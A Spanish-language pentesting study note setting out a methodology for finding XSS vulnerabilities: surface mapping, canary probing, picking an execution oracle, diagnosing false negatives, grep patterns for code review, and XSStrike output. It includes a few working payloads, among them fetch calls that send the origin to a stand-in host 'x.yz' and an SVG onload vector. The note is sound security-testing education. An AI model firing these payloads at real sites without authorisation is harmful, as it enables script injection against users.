---
tags:
  - Web/Red-Team
  - Pentesting/Enumeracion
  - XSS
Descripción: "Metodología para encontrar XSS sin depender de listas de payloads: mapear la superficie, sondear con canarios y descartar los falsos negativos"
Fecha de actualización: 2026-12-11
Nota previa: "[[04 - Contextos de inyección y el parser HTML]]"
Nota siguiente: "[[06 - Blind XSS]]"
Area: "[[XSS.base|XSS]]"
---
Encontrar un XSS en una aplicación moderna no se parece a probar payloads de una lista. <mark style="background: #ADCCFFA6;">El procedimiento que funciona es: mapear dónde puede entrar texto, sondear con canarios para ver qué sobrevive, identificar el [[04 - Contextos de inyección y el parser HTML|contexto]] y solo entonces construir el payload</mark>. Esta nota es ese procedimiento; el instrumental que lo automatiza está en [[08 - Herramientas para XSS]].

# Paso 1: mapear la superficie de entrada

El error más común es buscar solo en campos de formulario. <mark style="background: #FFB86CA6;">Cualquier texto que la aplicación acabe mostrando es candidato</mark>, y los sitios menos obvios son los que menos se auditan:

| Superficie | Por qué se olvida |
| - | - |
| Parámetros de URL no enlazados (`?debug=`, `?lang=`, `?redirect=`) | No aparecen navegando: hay que descubrirlos por fuzzing o en URLs históricas |
| **Fragmento** (`#...`) | No llega al servidor; solo aparece en DOM XSS |
| **Cabeceras HTTP** (`Referer`, `User-Agent`, `X-Forwarded-Host`, `Origin`, cookies) | Nadie piensa en ellas como entrada de usuario |
| **Nombre de ficheros subidos** y metadatos EXIF | Se validan la extensión y el tamaño, casi nunca el nombre |
| **SVG subidos** | Un SVG es XML con `<script>` legítimo: si se sirve inline o con `Content-Type: image/svg+xml` en el mismo origen, ejecuta |
| Renderizadores de **Markdown** | `[x](javascript:alert(1))`, HTML inline permitido, referencias de imagen |
| **Generadores de PDF** server-side | Chromium headless renderizando tu HTML: XSS → a veces lectura de ficheros locales |
| **Exportaciones** (CSV, XLSX) y plantillas de **email** | Rutas de código distintas, sin la codificación de la vista web |
| Páginas de **error** del servidor y del framework | Fuera del sistema de plantillas que codifica |
| Paneles **internos** | Nunca los ves: territorio del [[06 - Blind XSS\|blind XSS]] |

> [!important]+ Prioriza por "¿quién escribió este código?"
> No todas las superficies rinden igual. <mark style="background: #8000E1A6;">Busca donde el framework **no** está puesto</mark>: una página de error, un widget legacy, un generador de PDF, un endpoint de exportación, un microservicio escrito a mano. Si la aplicación es un React moderno, el XSS no va a estar en un componente que interpola `{dato}` — va a estar en el único sitio donde alguien necesitó meter HTML y usó una escotilla. Esa heurística reduce el espacio de búsqueda en un orden de magnitud.

# Paso 2: sondear con canarios, no con payloads

Lanzar `<script>alert(1)</script>` como primer intento desperdicia información: si falla, no sabes **por qué**. El sondeo en dos fases es más rápido y mucho más informativo.

**Canario de localización.** Una cadena única y alfanumérica, que ningún filtro va a bloquear:

```text
zq1canaryzq1
```

Envíala en cada parámetro y busca **todas** sus apariciones en la respuesta. Lo que obtienes es el mapa de reflejos: cuántos hay y en qué contexto cae cada uno.

**Canario de caracteres.** Sobre cada reflejo encontrado, mide qué caracteres sobreviven:

```text
zq1'"<>&/\`=(){}zq1
```

Y compara lo enviado con lo recibido, carácter a carácter:

| Lo que ves en la respuesta | Qué significa |
| - | - |
| Todo crudo | <mark style="background: #FF5582A6;">Contexto abierto: construye el payload del contexto</mark> |
| `&lt;` `&gt;` pero `"` crudo | HTML codificado, comillas no → explotable si caes **dentro de un atributo** |
| `"` → `&quot;` pero `<` crudo | Lo contrario: explotable en el cuerpo, no en atributo |
| Todo codificado | Ese reflejo está cerrado. Pasa al siguiente |
| El carácter **desaparece** | Hay un filtro que elimina, no codifica → candidato a [[07 - Evasión y ofuscación de XSS\|bypass por anidamiento]] |
| La petición se bloquea entera (`403`) | WAF, no codificación. Problema distinto |

<mark style="background: #ADCCFFA6;">Esa tabla de dos columnas es el hallazgo real del descubrimiento</mark>: te dice si hay algo que explotar y con qué herramientas, antes de haber escrito un solo payload.

# Paso 3: elegir el oráculo

Qué usas para saber que ejecutó. La elección importa porque un oráculo mal elegido produce falsos negativos:

```javascript
alert(window.origin)   // visual; falla en iframes cross-origin, sandbox sin allow-modals y headless
print()                // sobrevive a algunos bloqueos de alert
console.log('xss')     // visible en DevTools aunque no haya UI
document.title='xss'   // observable sin consola
fetch('//x.yz/?o='+origin)   // el único que funciona en cualquier contexto
```

<mark style="background: #FFB8EBA6;">Para cualquier cosa que no sea un lab, usa el callback de red</mark>: funciona en contextos sin interfaz (generadores de PDF, bots de previsualización) y te da además el origen de ejecución. Detalle en [[01 - XSS Almacenado]].

# Paso 4: descartar falsos negativos

Esta es la parte que distingue una auditoría seria. <mark style="background: #FF5582A6;">"Mi payload no ejecutó" tiene al menos ocho causas, y solo una es "no hay XSS"</mark>:

1. **Contexto equivocado.** El payload era para el cuerpo HTML y caíste en un atributo. La causa número uno.
2. **Oráculo bloqueado.** Ejecutó, pero el `alert` estaba suprimido o no había nadie mirando.
3. **Truncamiento.** El campo tiene un límite de longitud y el payload llegó cortado. Prueba uno corto: `<svg onload=fetch('//x.yz')>`.
4. **Filtro parcial.** Se eliminó una parte (`script`, `on`) y lo demás pasó: toca [[07 - Evasión y ofuscación de XSS|evasión]], no rendirse.
5. **CSP.** El script se cargó y el navegador se negó a ejecutarlo. Mira la consola: el mensaje de violación lo dice explícitamente. Es un hallazgo distinto, no un no-hallazgo.
6. **Requiere interacción.** `onclick`/`onmouseover` necesitan que alguien actúe. Usa eventos que disparan solos: `onload`, `onerror`, `autofocus onfocus`, `ontoggle`.
7. **Ejecuta en otro sitio.** Es [[06 - Blind XSS|blind]]: dispara en una interfaz que no ves. Siembra un callback y espera.
8. **El reflejo está en otra vista.** Se almacenó y se renderiza sin codificar en una página distinta de la que mirabas.

> [!warning]+ La consola del navegador es el mejor amigo del descubrimiento
> Casi todo lo anterior se diagnostica abriendo la consola. Un `Refused to execute inline script because it violates the following Content Security Policy directive` te dice que hay inyección **y** que el problema es la CSP. Un `Uncaught SyntaxError` en una línea de tu payload te dice que estás dentro de un contexto JS y que has roto la sintaxis a medias. <mark style="background: #FF5582A6;">Probar payloads sin mirar la consola es trabajar a ciegas teniendo la luz al lado</mark>.

# El atajo: revisión de código

Cuando tienes el código —aplicación open-source, un *whitebox*, o fuentes filtradas por un [[14 - Introducción a XXE|XXE]]/LFI—, la detección deja de ser estadística y pasa a ser determinista. Buscas los sinks y trazas hacia atrás:

```shell-session
$ grep -rnE "innerHTML|outerHTML|insertAdjacentHTML|document\.write" --include="*.js" --include="*.ts" .
$ grep -rnE "dangerouslySetInnerHTML|v-html|bypassSecurityTrust|\{@html" -r src/
$ grep -rnE "\beval\(|new Function\(|setTimeout\(['\"]|setInterval\(['\"]" --include="*.js" .
```

Y en el back-end, las plantillas que desactivan el escape automático, que es donde se concentran los XSS de las aplicaciones con framework:

```shell-session
$ grep -rn "| *safe\b\|{% *autoescape *off" --include="*.html" .   # Jinja2 / Django
$ grep -rn "{{{" --include="*.hbs" .                                 # Handlebars (triple llave)
$ grep -rn "<%==\|raw(" --include="*.erb" .                          # ERB / Rails
```

<mark style="background: #8000E1A6;">En aplicaciones muy expuestas —las que ya han pasado por escáneres antes de publicarse— la revisión de código es la única vía que encuentra lo que sobrevivió al lanzamiento</mark>.

# Sobre los escáneres automáticos

Tienen su sitio, pero conviene saber qué hacen realmente. <mark style="background: #ADCCFFA6;">Un escáner activo inyecta payloads y compara el HTML resultante; un escáner pasivo analiza el JS buscando sinks</mark>. Lo que casi ninguno hace bien es razonar sobre el contexto.

```shell-session
$ python xsstrike.py -u "http://target.htb/index.php?task=test"

[~] Checking for DOM vulnerabilities
[!] Testing parameter: task
[!] Reflections found: 1
[+] Payload: <HtMl%09onPoIntERENTER+=+confirm()>
[!] Efficiency: 100
```

> [!warning]+ Reflejado no es ejecutado
> <mark style="background: #FF5582A6;">Que un escáner encuentre tu payload en la respuesta no significa que se ejecute</mark>: puede estar dentro de un atributo cerrado, en un comentario, en un `<textarea>`, o bloqueado por CSP. El `Efficiency: 100` de la salida de arriba mide **reflejo**, no ejecución. Confirma siempre a mano antes de reportar: un informe con un falso positivo quema tu credibilidad en el programa durante meses, y un `Impact: high` sin PoC ejecutable se cierra como *informational*.

Localizar la vulnerabilidad rara vez basta. Cuando el punto de ejecución está en una interfaz que no ves, el procedimiento cambia por completo: [[06 - Blind XSS]].

> [!info]+ Fuentes de referencia
> - [OWASP WSTG — Testing for Reflected and DOM-based XSS](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/01-Testing_for_Reflected_Cross_Site_Scripting)
> - [PortSwigger — Finding and testing for XSS](https://portswigger.net/web-security/cross-site-scripting#how-to-find-and-test-for-cross-site-scripting-vulnerabilities)
> - [PayloadsAllTheThings — XSS Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XSS%20Injection)
